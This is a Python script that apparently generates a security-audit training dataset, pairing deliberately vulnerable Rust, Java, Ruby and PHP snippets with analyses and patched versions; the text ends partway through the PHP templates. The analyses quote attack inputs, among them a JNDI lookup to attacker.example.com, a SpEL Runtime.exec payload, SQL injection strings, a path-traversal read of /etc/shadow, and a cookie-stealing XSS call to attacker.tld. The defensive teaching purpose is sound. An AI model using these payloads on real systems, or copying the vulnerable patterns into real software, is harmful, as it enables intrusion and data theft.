#!/usr/bin/env python3
"""Multilingual CVE/CWE Security Audit Dataset Generator (Rust, Java, Ruby, PHP).

Generates 3,600+ validated ChatML training records and 240 evaluation records across
20 CWE/CVE vulnerability families and 4 secure negative control templates.
"""

import json
import os

SYSTEM_PROMPT = (
    "You are an expert security auditor and vulnerability research engine. "
    "Inspect the provided source code for vulnerabilities, specify the CWE and severity, "
    "explain the exploit vector, and provide the production-ready secure patch."
)

DOMAINS = [
    {"ctx": "authentication microservice", "mod": "auth_gateway", "cls": "AuthGateway", "fn": "process_auth", "var": "cred_payload", "tbl": "user_accounts", "col": "account_id"},
    {"ctx": "fintech ledger engine", "mod": "ledger_core", "cls": "LedgerService", "fn": "handle_transfer", "var": "tx_packet", "tbl": "ledger_entries", "col": "tx_ref"},
    {"ctx": "webhook dispatch broker", "mod": "webhook_broker", "cls": "WebhookDispatcher", "fn": "dispatch_event", "var": "hook_input", "tbl": "webhook_targets", "col": "endpoint_id"},
    {"ctx": "cloud artifact storage API", "mod": "artifact_store", "cls": "ArtifactController", "fn": "fetch_artifact", "var": "blob_param", "tbl": "storage_objects", "col": "object_key"},
    {"ctx": "healthcare EHR portal", "mod": "ehr_records", "cls": "PatientRecordHandler", "fn": "load_record", "var": "chart_data", "tbl": "patient_charts", "col": "record_uid"},
    {"ctx": "CI/CD build runner", "mod": "pipeline_runner", "cls": "BuildExecutor", "fn": "run_job_step", "var": "job_spec", "tbl": "pipeline_runs", "col": "build_id"},
    {"ctx": "e-commerce checkout API", "mod": "checkout_api", "cls": "OrderProcessor", "fn": "finalize_order", "var": "cart_token", "tbl": "customer_orders", "col": "order_code"},
    {"ctx": "IoT telemetry ingestion gateway", "mod": "telemetry_ingest", "cls": "DeviceIngestor", "fn": "ingest_frame", "var": "sensor_frame", "tbl": "device_metrics", "col": "device_serial"},
    {"ctx": "enterprise SSO session manager", "mod": "sso_session", "cls": "SessionManager", "fn": "resolve_session", "var": "sso_ticket", "tbl": "active_sessions", "col": "session_token"},
    {"ctx": "multi-tenant analytics pipeline", "mod": "analytics_worker", "cls": "ReportAggregator", "fn": "compile_report", "var": "query_filter", "tbl": "tenant_reports", "col": "tenant_slug"},
    {"ctx": "payment settlement processor", "mod": "settlement_node", "cls": "SettlementController", "fn": "settle_batch", "var": "batch_payload", "tbl": "settlement_batches", "col": "batch_num"},
    {"ctx": "container orchestration daemon", "mod": "cluster_agent", "cls": "NodeSupervisor", "fn": "sync_container", "var": "spec_buffer", "tbl": "cluster_nodes", "col": "node_name"},
    {"ctx": "digital asset custody vault", "mod": "custody_vault", "cls": "VaultSigner", "fn": "verify_withdrawal", "var": "vault_req", "tbl": "vault_transfers", "col": "withdrawal_id"},
    {"ctx": "API rate-limiting proxy", "mod": "edge_proxy", "cls": "QuotaFilter", "fn": "inspect_request", "var": "header_token", "tbl": "api_quotas", "col": "client_key"},
    {"ctx": "document rendering worker", "mod": "doc_renderer", "cls": "TemplateEngine", "fn": "render_document", "var": "doc_template", "tbl": "rendered_docs", "col": "template_id"},
]

PROMPT_OPENERS = [
    "Audit this {lang} {ctx} implementation for security vulnerabilities:",
    "Perform a deep code security review on this {lang} snippet from our {ctx}:",
    "Inspect the following {lang} {ctx} handler for CWE weaknesses and provide a secure patch:",
    "Analyze this {lang} module ({mod}) for exploitable flaws and remediate any issues:",
    "Review this {lang} function `{fn}` in the {ctx} for potential security exploits:",
    "Identify any memory safety, injection, or deserialization vulnerabilities in this {lang} {ctx} code:",
    "Evaluate this {lang} production routine from `{mod}` for CVE/CWE compliance:",
    "Conduct a vulnerability assessment of this {lang} {ctx} endpoint and supply the hardened code:",
    "Check this {lang} {ctx} component (`{cls}`) for critical security flaws:",
    "Examine the following {lang} source code from `{mod}` and produce a full security audit report:",
]


def get_templates():
    return [
        # ==================== RUST (5 Vulnerable + 1 Secure) ====================
        {
            "lang": "rust",
            "lang_label": "Rust",
            "vuln": "Unsafe Raw Pointer Dereference & Out-of-Bounds Buffer Write",
            "cwe": "CWE-787 (Out-of-bounds Write) / CWE-119 (Improper Restriction of Operations within the Bounds of a Memory Buffer)",
            "severity": "Critical (CVSS 9.8)",
            "bad_code": (
                "pub fn {fn}(buf: &mut [u8], user_offset: usize, {var}: &[u8]) {{\n"
                "    unsafe {{\n"
                "        let dst = buf.as_mut_ptr().add(user_offset);\n"
                "        std::ptr::copy_nonoverlapping({var}.as_ptr(), dst, {var}.len());\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "The function `{fn}` performs unchecked pointer arithmetic inside an `unsafe` block via "
                "`buf.as_mut_ptr().add(user_offset)` and copies `{var}.len()` bytes using `copy_nonoverlapping`. "
                "If an attacker supplies `user_offset` or `{var}.len()` such that `user_offset + {var}.len() > buf.len()`, "
                "this triggers immediate Undefined Behavior (UB) and an out-of-bounds heap/stack write, corrupting adjacent "
                "memory structures or enabling arbitrary code execution."
            ),
            "remediation": (
                "Eliminate raw pointer manipulation in favor of safe, bounds-checked slice operations using "
                "`checked_add` and `.get_mut()`, returning a `Result` on out-of-range offsets."
            ),
            "good_code": (
                "pub fn {fn}(buf: &mut [u8], user_offset: usize, {var}: &[u8]) -> Result<(), &'static str> {{\n"
                "    let end = user_offset.checked_add({var}.len()).ok_or(\"integer overflow in offset\")?;\n"
                "    let target_slice = buf.get_mut(user_offset..end).ok_or(\"out-of-bounds slice write\")?;\n"
                "    target_slice.copy_from_slice({var});\n"
                "    Ok(())\n"
                "}}"
            ),
        },
        {
            "lang": "rust",
            "lang_label": "Rust",
            "vuln": "Double-Free & Use-After-Free via Unsound `Box::from_raw` Aliasing",
            "cwe": "CWE-415 (Double Free) / CWE-416 (Use After Free)",
            "severity": "Critical (CVSS 9.8)",
            "bad_code": (
                "pub struct {cls} {{\n"
                "    raw_ptr: *mut Vec<u8>,\n"
                "}}\n\n"
                "impl {cls} {{\n"
                "    pub fn {fn}(&self) -> usize {{\n"
                "        unsafe {{\n"
                "            let boxed = Box::from_raw(self.raw_ptr);\n"
                "            boxed.len()\n"
                "        }}\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "`{cls}::{fn}` takes `&self` and reconstructs an owning `Box::from_raw(self.raw_ptr)`. At the end of `{fn}`, "
                "`boxed` goes out of scope and deallocates the heap memory pointed to by `self.raw_ptr`. Any subsequent call to `{fn}` "
                "or drop of `{cls}` dereferences freed heap memory (Use-After-Free) and frees the allocation a second time (Double-Free), "
                "corrupting the allocator freelist."
            ),
            "remediation": (
                "Store owned data directly (or inside `Arc<Mutex<Vec<u8>>>` for shared ownership) instead of raw `*mut` pointers, "
                "preventing aliased `Box::from_raw` reconstruction."
            ),
            "good_code": (
                "use std::sync::{{Arc, Mutex}};\n\n"
                "pub struct {cls} {{\n"
                "    {var}: Arc<Mutex<Vec<u8>>>,\n"
                "}}\n\n"
                "impl {cls} {{\n"
                "    pub fn {fn}(&self) -> Result<usize, &'static str> {{\n"
                "        let guard = self.{var}.lock().map_err(|_| \"mutex poisoned\")?;\n"
                "        Ok(guard.len())\n"
                "    }}\n"
                "}}"
            ),
        },
        {
            "lang": "rust",
            "lang_label": "Rust",
            "vuln": "Data Race via Unsound `unsafe impl Sync` on Unsynchronized `UnsafeCell`",
            "cwe": "CWE-362 (Concurrent Execution using Shared Resource with Improper Synchronization)",
            "severity": "High (CVSS 8.1)",
            "bad_code": (
                "use std::cell::UnsafeCell;\n\n"
                "pub struct {cls} {{\n"
                "    {var}: UnsafeCell<Vec<u8>>,\n"
                "}}\n\n"
                "unsafe impl Sync for {cls} {{}}\n\n"
                "impl {cls} {{\n"
                "    pub fn {fn}(&self, byte: u8) {{\n"
                "        unsafe {{ (*self.{var}.get()).push(byte); }}\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "Declaring `unsafe impl Sync for {cls}` bypasses Rust's borrow checker and allows multiple threads to invoke "
                "`{fn}(&self)` concurrently. Because `(*self.{var}.get()).push(byte)` mutates the underlying `Vec<u8>` without synchronization, "
                "concurrent threads trigger a data race during vector reallocation, resulting in dangling pointers and heap corruption."
            ),
            "remediation": (
                "Remove `UnsafeCell` and the unsound `unsafe impl Sync`. Protect shared mutable state using `std::sync::RwLock` or `Mutex`."
            ),
            "good_code": (
                "use std::sync::RwLock;\n\n"
                "pub struct {cls} {{\n"
                "    {var}: RwLock<Vec<u8>>,\n"
                "}}\n\n"
                "impl {cls} {{\n"
                "    pub fn {fn}(&self, byte: u8) -> Result<(), &'static str> {{\n"
                "        let mut guard = self.{var}.write().map_err(|_| \"lock poisoned\")?;\n"
                "        guard.push(byte);\n"
                "        Ok(())\n"
                "    }}\n"
                "}}"
            ),
        },
        {
            "lang": "rust",
            "lang_label": "Rust",
            "vuln": "Integer Overflow in Heap Layout Allocation Calculation",
            "cwe": "CWE-190 (Integer Overflow or Wraparound) / CWE-131 (Incorrect Calculation of Buffer Size)",
            "severity": "High (CVSS 8.6)",
            "bad_code": (
                "use std::alloc::{{alloc, Layout}};\n\n"
                "pub unsafe fn {fn}(record_count: usize, record_stride: usize) -> *mut u8 {{\n"
                "    let total_size = record_count * record_stride;\n"
                "    let layout = Layout::from_size_align_unchecked(total_size, 8);\n"
                "    alloc(layout)\n"
                "}}"
            ),
            "analysis": (
                "In release builds where integer overflow checks are disabled by default, `record_count * record_stride` wraps around "
                "`usize::MAX` if an attacker passes large values (e.g., `record_count = (usize::MAX / 16) + 2`, `record_stride = 16`). "
                "Furthermore, `Layout::from_size_align_unchecked` skips alignment/size invariants, allocating a tiny buffer that subsequent "
                "writes immediately overflow."
            ),
            "remediation": (
                "Use `checked_mul` to compute allocation byte sizes and validate the layout via `Layout::from_size_align`, returning a safe `Vec<u8>`."
            ),
            "good_code": (
                "pub fn {fn}(record_count: usize, record_stride: usize) -> Result<Vec<u8>, &'static str> {{\n"
                "    let total_size = record_count\n"
                "        .checked_mul(record_stride)\n"
                "        .ok_or(\"allocation size multiplication overflow\")?;\n"
                "    if total_size == 0 || total_size > 64 * 1024 * 1024 {{\n"
                "        return Err(\"invalid allocation size\");\n"
                "    }}\n"
                "    Ok(vec![0u8; total_size])\n"
                "}}"
            ),
        },
        {
            "lang": "rust",
            "lang_label": "Rust",
            "vuln": "Uninitialized Heap Memory Exposure via Premature `Vec::set_len`",
            "cwe": "CWE-908 (Use of Uninitialized Resource) / CVE-2020-36317",
            "severity": "High (CVSS 7.5)",
            "bad_code": (
                "use std::io::Read;\n\n"
                "pub fn {fn}<R: Read>(mut reader: R, requested_len: usize) -> std::io::Result<Vec<u8>> {{\n"
                "    let mut {var} = Vec::with_capacity(requested_len);\n"
                "    unsafe {{ {var}.set_len(requested_len); }}\n"
                "    let _ = reader.read(&mut {var})?;\n"
                "    Ok({var})\n"
                "}}"
            ),
            "analysis": (
                "Calling `unsafe {{ {var}.set_len(requested_len) }}` on a newly allocated `Vec` exposes uninitialized heap bytes "
                "(potentially containing residual cryptographic keys or tokens from freed allocations). Moreover, `reader.read(&mut {var})` "
                "is allowed to perform a short read (`n < requested_len`), leaving the remaining `requested_len - n` bytes uninitialized "
                "in the returned vector."
            ),
            "remediation": (
                "Zero-initialize the buffer (`vec![0u8; requested_len]`) or use `reader.take(limit).read_to_end(&mut buf)` and truncate to the exact byte count read."
            ),
            "good_code": (
                "use std::io::Read;\n\n"
                "pub fn {fn}<R: Read>(mut reader: R, requested_len: usize) -> std::io::Result<Vec<u8>> {{\n"
                "    let capped_len = requested_len.min(1024 * 1024);\n"
                "    let mut {var} = vec![0u8; capped_len];\n"
                "    let bytes_read = reader.read(&mut {var})?;\n"
                "    {var}.truncate(bytes_read);\n"
                "    Ok({var})\n"
                "}}"
            ),
        },
        {
            "lang": "rust",
            "lang_label": "Rust",
            "is_secure": True,
            "code": (
                "use hmac::{{Hmac, Mac}};\n"
                "use sha2::Sha256;\n"
                "use subtle::ConstantTimeEq;\n\n"
                "pub fn {fn}(secret: &[u8], {var}: &[u8], expected_tag: &[u8]) -> Result<bool, &'static str> {{\n"
                "    let mut mac = Hmac::<Sha256>::new_from_slice(secret)\n"
                "        .map_err(|_| \"invalid HMAC key length\")?;\n"
                "    mac.update({var});\n"
                "    let computed = mac.finalize().into_bytes();\n"
                "    Ok(bool::from(computed.as_slice().ct_eq(expected_tag)))\n"
                "}}"
            ),
            "secure_notes": (
                "1. **Memory Safety**: Uses 100% safe Rust slice abstractions with zero `unsafe` blocks or raw pointer dereferences.\n"
                "2. **Cryptographic Integrity**: Computes HMAC-SHA256 over `{var}` with proper key initialization checks.\n"
                "3. **Constant-Time Verification**: Compares the MAC tag using `subtle::ConstantTimeEq::ct_eq`, eliminating timing side-channel leaks."
            ),
        },

        # ==================== JAVA (5 Vulnerable + 1 Secure) ====================
        {
            "lang": "java",
            "lang_label": "Java",
            "vuln": "JNDI Injection & Remote Class Loading (Log4Shell / Lookup Injection)",
            "cwe": "CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement) / CVE-2021-44228",
            "severity": "Critical (CVSS 10.0)",
            "bad_code": (
                "import javax.naming.InitialContext;\n"
                "import javax.naming.NamingException;\n"
                "import jakarta.servlet.http.HttpServletRequest;\n\n"
                "public class {cls} {{\n"
                "    public Object {fn}(HttpServletRequest request) throws NamingException {{\n"
                "        String {var} = request.getParameter(\"resourceName\");\n"
                "        InitialContext ctx = new InitialContext();\n"
                "        return ctx.lookup({var});\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "Passing user-controlled input `{var}` directly to `InitialContext.lookup()` allows an attacker to trigger arbitrary "
                "JNDI lookups over LDAP, RMI, or DNS (e.g., `resourceName=ldap://attacker.example.com:1389/ExploitPayload`). "
                "The JVM connects to the attacker's server and deserializes or loads remote Java Naming references/factory classes, "
                "resulting in full unauthenticated Remote Code Execution (RCE)."
            ),
            "remediation": (
                "Never pass untrusted input into JNDI `lookup()`. Restrict lookups strictly to a static allowlist of local `java:comp/env/` bindings."
            ),
            "good_code": (
                "import java.util.Set;\n"
                "import javax.naming.InitialContext;\n"
                "import javax.naming.NamingException;\n"
                "import jakarta.servlet.http.HttpServletRequest;\n\n"
                "public class {cls} {{\n"
                "    private static final Set<String> ALLOWED_RESOURCES = Set.of(\n"
                "        \"jdbc/PrimaryDataSource\",\n"
                "        \"jms/EventQueue\"\n"
                "    );\n\n"
                "    public Object {fn}(HttpServletRequest request) throws NamingException {{\n"
                "        String {var} = request.getParameter(\"resourceName\");\n"
                "        if ({var} == null || !ALLOWED_RESOURCES.contains({var})) {{\n"
                "            throw new SecurityException(\"Unauthorized JNDI resource requested\");\n"
                "        }}\n"
                "        InitialContext ctx = new InitialContext();\n"
                "        return ctx.lookup(\"java:comp/env/\" + {var});\n"
                "    }}\n"
                "}}"
            ),
        },
        {
            "lang": "java",
            "lang_label": "Java",
            "vuln": "Insecure Java Deserialization via `ObjectInputStream.readObject()`",
            "cwe": "CWE-502 (Deserialization of Untrusted Data)",
            "severity": "Critical (CVSS 9.8)",
            "bad_code": (
                "import java.io.ByteArrayInputStream;\n"
                "import java.io.ObjectInputStream;\n"
                "import java.util.Base64;\n\n"
                "public class {cls} {{\n"
                "    public Object {fn}(String {var}) throws Exception {{\n"
                "        byte[] data = Base64.getDecoder().decode({var});\n"
                "        try (ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(data))) {{\n"
                "            return ois.readObject();\n"
                "        }}\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "`ObjectInputStream.readObject()` instantiates arbitrary classes present on the application classpath and invokes their "
                "`readObject()` / `readResolve()` hooks before the caller can cast or inspect the returned object. An attacker can send a "
                "serialized ysoserial gadget chain (such as `CommonsCollections` or `TemplatesImpl`) in `{var}` to execute arbitrary OS commands."
            ),
            "remediation": (
                "Replace native Java serialization with structured JSON parsing bound to an explicit DTO, or enforce a strict JEP 290 `ObjectInputFilter` allowlist."
            ),
            "good_code": (
                "import java.io.ByteArrayInputStream;\n"
                "import java.io.ObjectInputFilter;\n"
                "import java.io.ObjectInputStream;\n"
                "import java.util.Base64;\n\n"
                "public class {cls} {{\n"
                "    private static final ObjectInputFilter SAFE_FILTER =\n"
                "        ObjectInputFilter.Config.createFilter(\"maxdepth=3;maxarray=64;java.lang.String;!*\" );\n\n"
                "    public String {fn}(String {var}) throws Exception {{\n"
                "        byte[] data = Base64.getDecoder().decode({var});\n"
                "        try (ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(data))) {{\n"
                "            ois.setObjectInputFilter(SAFE_FILTER);\n"
                "            return (String) ois.readObject();\n"
                "        }}\n"
                "    }}\n"
                "}}"
            ),
        },
        {
            "lang": "java",
            "lang_label": "Java",
            "vuln": "Spring Expression Language (SpEL) Remote Code Execution",
            "cwe": "CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)",
            "severity": "Critical (CVSS 9.8)",
            "bad_code": (
                "import org.springframework.expression.Expression;\n"
                "import org.springframework.expression.ExpressionParser;\n"
                "import org.springframework.expression.spel.standard.SpelExpressionParser;\n"
                "import org.springframework.expression.spel.support.StandardEvaluationContext;\n\n"
                "public class {cls} {{\n"
                "    public Object {fn}(String {var}) {{\n"
                "        ExpressionParser parser = new SpelExpressionParser();\n"
                "        StandardEvaluationContext ctx = new StandardEvaluationContext();\n"
                "        Expression exp = parser.parseExpression({var});\n"
                "        return exp.getValue(ctx);\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "Evaluating untrusted user input `{var}` with `SpelExpressionParser` against `StandardEvaluationContext` grants full reflective "
                "access to the JVM, including the `T(...)` type operator. An attacker can pass:\n"
                "`T(java.lang.Runtime).getRuntime().exec('id')`\n"
                "to execute arbitrary operating system commands on the host."
            ),
            "remediation": (
                "Never evaluate raw user strings as SpEL expressions, or restrict evaluation using `SimpleEvaluationContext.forReadOnlyDataBinding()` "
                "which disables type references (`T(...)`), constructors, and method invocation."
            ),
            "good_code": (
                "import java.util.Map;\n"
                "import org.springframework.expression.Expression;\n"
                "import org.springframework.expression.ExpressionParser;\n"
                "import org.springframework.expression.spel.standard.SpelExpressionParser;\n"
                "import org.springframework.expression.spel.support.SimpleEvaluationContext;\n\n"
                "public class {cls} {{\n"
                "    public Object {fn}(String {var}, Map<String, Object> bindings) {{\n"
                "        if (!{var}.matches(\"^[a-zA-Z0-9_\\\\.]+$\")) {{\n"
                "            throw new IllegalArgumentException(\"Invalid property path expression\");\n"
                "        }}\n"
                "        ExpressionParser parser = new SpelExpressionParser();\n"
                "        SimpleEvaluationContext ctx = SimpleEvaluationContext.forReadOnlyDataBinding().build();\n"
                "        Expression exp = parser.parseExpression({var});\n"
                "        return exp.getValue(ctx, bindings);\n"
                "    }}\n"
                "}}"
            ),
        },
        {
            "lang": "java",
            "lang_label": "Java",
            "vuln": "JDBC SQL Injection via Dynamic Query Concatenation",
            "cwe": "CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)",
            "severity": "Critical (CVSS 9.8)",
            "bad_code": (
                "import java.sql.Connection;\n"
                "import java.sql.ResultSet;\n"
                "import java.sql.Statement;\n\n"
                "public class {cls} {{\n"
                "    public ResultSet {fn}(Connection conn, String {var}) throws Exception {{\n"
                "        Statement stmt = conn.createStatement();\n"
                "        String sql = \"SELECT * FROM {tbl} WHERE {col} = '\" + {var} + \"'\";\n"
                "        return stmt.executeQuery(sql);\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "Concatenating `{var}` directly into a raw SQL query executed by `Statement.executeQuery()` enables SQL Injection. "
                "An attacker supplying `' OR '1'='1' --` or `' UNION SELECT username, password_hash FROM admins --` can bypass filters "
                "and exfiltrate the entire `{tbl}` database."
            ),
            "remediation": (
                "Use JDBC `PreparedStatement` with `?` parameter binding so user input is treated strictly as a typed literal by the database driver."
            ),
            "good_code": (
                "import java.sql.Connection;\n"
                "import java.sql.PreparedStatement;\n"
                "import java.sql.ResultSet;\n\n"
                "public class {cls} {{\n"
                "    public ResultSet {fn}(Connection conn, String {var}) throws Exception {{\n"
                "        String sql = \"SELECT * FROM {tbl} WHERE {col} = ?\";\n"
                "        PreparedStatement pstmt = conn.prepareStatement(sql);\n"
                "        pstmt.setString(1, {var});\n"
                "        return pstmt.executeQuery();\n"
                "    }}\n"
                "}}"
            ),
        },
        {
            "lang": "java",
            "lang_label": "Java",
            "vuln": "Arbitrary File Read via Path Traversal (`CWE-22`)",
            "cwe": "CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)",
            "severity": "High (CVSS 8.6)",
            "bad_code": (
                "import java.io.File;\n"
                "import java.nio.file.Files;\n\n"
                "public class {cls} {{\n"
                "    private static final File BASE_DIR = new File(\"/var/app/{mod}\");\n\n"
                "    public byte[] {fn}(String {var}) throws Exception {{\n"
                "        File target = new File(BASE_DIR, {var});\n"
                "        return Files.readAllBytes(target.toPath());\n"
                "    }}\n"
                "}}"
            ),
            "analysis": (
                "`new File(BASE_DIR, {var})` simply joins path segments without resolving or restricting `../` parent directory sequences. "
                "Passing `{var} = \"../../../../etc/shadow\"` escapes `BASE_DIR` and allows an attacker to read arbitrary sensitive files from the filesystem."
            ),
            "remediation": (
                "Resolve canonical/normalized paths using `Path.normalize()` and `toRealPath()`, and verify that the resolved path starts with the canonical base directory."
            ),
            "good_code": (
                "import java.nio.file.Files;\n"
                "import java.nio.file.Path;\n"
                "import java.nio.file.Paths;\n\n"
                "public class {cls} {{\n"
                "    private static final Path BASE_DIR = Paths.get(\"/var/app/{mod}\").toAbsolutePath().normalize();\n\n"
                "    public byte[] {fn}(String {var}) throws Exception {{\n"
                "        Path resolved = BASE_DIR.resolve({var}).normalize();\n"
                "        if (!resolved.startsWith(BASE_DIR)) {{\n"
                "            throw new SecurityException(\"Path traversal attempt blocked\");\n"
                "        }}\n"
                "        return Files.readAllBytes(resolved);\n"
                "    }}\n"
                "}}"
            ),
        },
        {
            "lang": "java",
            "lang_label": "Java",
            "is_secure": True,
            "code": (
                "import java.nio.charset.StandardCharsets;\n"
                "import java.security.MessageDigest;\n"
                "import javax.crypto.Mac;\n"
                "import javax.crypto.spec.SecretKeySpec;\n\n"
                "public class {cls} {{\n"
                "    public boolean {fn}(byte[] secretKey, String {var}, byte[] providedMac) throws Exception {{\n"
                "        Mac hmac = Mac.getInstance(\"HmacSHA256\");\n"
                "        hmac.init(new SecretKeySpec(secretKey, \"HmacSHA256\"));\n"
                "        byte[] expectedMac = hmac.doFinal({var}.getBytes(StandardCharsets.UTF_8));\n"
                "        return MessageDigest.isEqual(expectedMac, providedMac);\n"
                "    }}\n"
                "}}"
            ),
            "secure_notes": (
                "1. **Strong Cryptographic Primitive**: Uses standard JCA `HmacSHA256` with explicit UTF-8 byte encoding.\n"
                "2. **Timing Attack Resistance**: Verifies MAC equality via `MessageDigest.isEqual()`, which executes a constant-time byte array comparison."
            ),
        },

        # ==================== RUBY (5 Vulnerable + 1 Secure) ====================
        {
            "lang": "ruby",
            "lang_label": "Ruby",
            "vuln": "Insecure YAML / Marshal Deserialization Remote Code Execution",
            "cwe": "CWE-502 (Deserialization of Untrusted Data) / CVE-2013-0156",
            "severity": "Critical (CVSS 9.8)",
            "bad_code": (
                "require 'yaml'\n\n"
                "class {cls}\n"
                "  def {fn}({var})\n"
                "    parsed = YAML.load({var})\n"
                "    parsed['{col}']\n"
                "  end\n"
                "end"
            ),
            "analysis": (
                "In Ruby/Psych, `YAML.load` (or `YAML.unsafe_load` / `Marshal.load`) allows arbitrary Ruby class instantiation via `!ruby/object:` tags "
                "(such as `Gem::Installer`, `Gem::Requirement`, or `ERB`). An attacker supplying a crafted YAML gadget chain in `{var}` achieves immediate "
                "Remote Code Execution (RCE) during parsing."
            ),
            "remediation": (
                "Always use `YAML.safe_load` with explicit `permitted_classes` (or `JSON.parse`) when parsing untrusted input."
            ),
            "good_code": (
                "require 'yaml'\n\n"
                "class {cls}\n"
                "  def {fn}({var})\n"
                "    parsed = YAML.safe_load({var}, permitted_classes: [Symbol], aliases: false)\n"
                "    return nil unless parsed.is_a?(Hash)\n"
                "    parsed['{col}']\n"
                "  end\n"
                "end"
            ),
        },
        {
            "lang": "ruby",
            "lang_label": "Ruby",
            "vuln": "OS Command Injection via `Kernel#open` & Shell Interpolation",
            "cwe": "CWE-78 (Improper Neutralization of Special Elements used in an OS Command)",
            "severity": "Critical (CVSS 9.8)",
            "bad_code": (
                "class {cls}\n"
                "  def {fn}({var})\n"
                "    content = open({var}).read\n"
                "    system(\"gzip -c #{{{var}}} > /tmp/{mod}.gz\")\n"
                "    content\n"
                "  end\n"
                "end"
            ),
            "analysis": (
                "1. Ruby's `Kernel#open` spawns a subshell if the argument starts with a pipe character (`|id > /tmp/pwned`).\n"
                "2. Passing interpolated strings to `system(\"gzip -c #{{{var}}} ...\")` allows shell metacharacter injection (`;`, `&&`, `$(...)`)."
            ),
            "remediation": (
                "Use `File.read` with strict canonical path containment instead of `Kernel#open`, and pass external command arguments as an array to `Open3.capture2e` without shell invocation."
            ),
            "good_code": (
                "require 'open3'\n\n"
                "class {cls}\n"
                "  BASE_DIR = File.realpath('/var/app/{mod}').freeze\n\n"
                "  def {fn}({var})\n"
                "    safe_name = File.basename({var}.to_s)\n"
                "    full_path = File.expand_path(safe_name, BASE_DIR)\n"
                "    raise SecurityError, 'Invalid path' unless full_path.start_with?(\"#{{BASE_DIR}}/\")\n\n"
                "    out, status = Open3.capture2e('gzip', '-c', '--', full_path)\n"
                "    raise 'Compression failed' unless status.success?\n"
                "    File.read(full_path)\n"
                "  end\n"
                "end"
            ),
        },
        {
            "lang": "ruby",
            "lang_label": "Ruby",
            "vuln": "Rails Mass Assignment & Privilege Escalation (`CWE-915`)",
            "cwe": "CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)",
            "severity": "High (CVSS 8.8)",
            "bad_code": (
                "class {cls} < ApplicationController\n"
                "  def {fn}\n"
                "    record = Account.new(params[:{var}].permit!)\n"
                "    record.save!\n"
                "    render json: {{ status: 'ok', id: record.id }}\n"
                "  end\n"
                "end"
            ),
            "analysis": (
                "Calling `params[:{var}].permit!` (or `.to_unsafe_h`) disables Rails Strong Parameters protection and permits every user-supplied attribute "
                "to be mass-assigned onto `Account`. An attacker can inject privileged fields such as `{{\"role\": \"superadmin\", \"verified\": true}}` "
                "to escalate privileges."
            ),
            "remediation": (
                "Enforce Rails Strong Parameters using `params.require(:{var}).permit(...)` with an explicit allowlist of non-sensitive fields."
            ),
            "good_code": (
                "class {cls} < ApplicationController\n"
                "  def {fn}\n"
                "    record = Account.new(allowed_params)\n"
                "    record.save!\n"
                "    render json: {{ status: 'ok', id: record.id }}\n"
                "  end\n\n"
                "  private\n\n"
                "  def allowed_params\n"
                "    params.require(:{var}).permit(:display_name, :{col}, :timezone)\n"
                "  end\n"
                "end"
            ),
        },
        {
            "lang": "ruby",
            "lang_label": "Ruby",
            "vuln": "Cross-Site Scripting (XSS) via Unescaped `.html_safe` / `raw` Rendering",
            "cwe": "CWE-79 (Improper Neutralization of Input During Web Page Generation)",
            "severity": "High (CVSS 7.5)",
            "bad_code": (
                "class {cls}Helper\n"
                "  def {fn}({var})\n"
                "    \"<div class='{mod}-badge'>#{{{var}}}</div>\".html_safe\n"
                "  end\n"
                "end"
            ),
            "analysis": (
                "Interpolating raw user input `{var}` into an HTML string and marking the entire string `.html_safe` bypasses Rails/ERB automatic output encoding. "
                "An attacker supplying `<script>fetch('https://attacker.tld/steal?c='+document.cookie)</script>` achieves Stored or Reflected XSS."
            ),
            "remediation": (
                "Use `ERB::Util.html_escape` (`h()`) on untrusted values before interpolation, or build tags using Rails' `content_tag` helper."
            ),
            "good_code": (
                "require 'erb'\n\n"
                "class {cls}Helper\n"
                "  def {fn}({var})\n"
                "    escaped = ERB::Util.html_escape({var}.to_s)\n"
                "    \"<div class='{mod}-badge'>#{{escaped}}</div>\".html_safe\n"
                "  end\n"
                "end"
            ),
        },
        {
            "lang": "ruby",
            "lang_label": "Ruby",
            "vuln": "ActiveRecord SQL Injection via String Interpolation",
            "cwe": "CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)",
            "severity": "Critical (CVSS 9.8)",
            "bad_code": (
                "class {cls}\n"
                "  def {fn}({var})\n"
                "    Record.where(\"{col} = '#{{{var}}}' AND active = 1\").first\n"
                "  end\n"
                "end"
            ),
            "analysis": (
                "Interpolating `#{{{var}}}` directly inside an ActiveRecord `.where(...)` SQL string allows an attacker to inject arbitrary SQL predicates "
                "such as `' OR 1=1 --`, bypassing authentication or dumping records from `{tbl}`."
            ),
            "remediation": (
                "Pass conditions as a key-value Hash or use positional `?` bind parameters in ActiveRecord queries."
            ),
            "good_code": (
                "class {cls}\n"
                "  def {fn}({var})\n"
                "    Record.where({col}: {var}.to_s, active: true).first\n"
                "  end\n"
                "end"
            ),
        },
        {
            "lang": "ruby",
            "lang_label": "Ruby",
            "is_secure": True,
            "code": (
                "require 'openssl'\n"
                "require 'rack/utils'\n\n"
                "class {cls}\n"
                "  def {fn}(secret_key, {var}, provided_signature)\n"
                "    computed = OpenSSL::HMAC.hexdigest('SHA256', secret_key, {var}.to_s)\n"
                "    Rack::Utils.secure_compare(computed, provided_signature.to_s)\n"
                "  end\n"
                "end"
            ),
            "secure_notes": (
                "1. **Cryptographic Verification**: Uses `OpenSSL::HMAC.hexdigest('SHA256', ...)` for message authentication.\n"
                "2. **Timing Side-Channel Protection**: Uses `Rack::Utils.secure_compare` to perform constant-time string comparison."
            ),
        },

        # ==================== PHP (5 Vulnerable + 1 Secure) ====================
        {
            "lang": "php",
            "lang_label": "PHP",
            "vuln": "PHP Object Injection via Untrusted `unserialize()`",
            "cwe": "CWE-502 (Deserialization of Untrusted Data)",
            "severity": "Critical (CVSS 9.8)",
            "bad_code": (
                "<?php\n"
                "class {cls} {{\n"
                "    public function {fn}(string ${var}) {{\n"
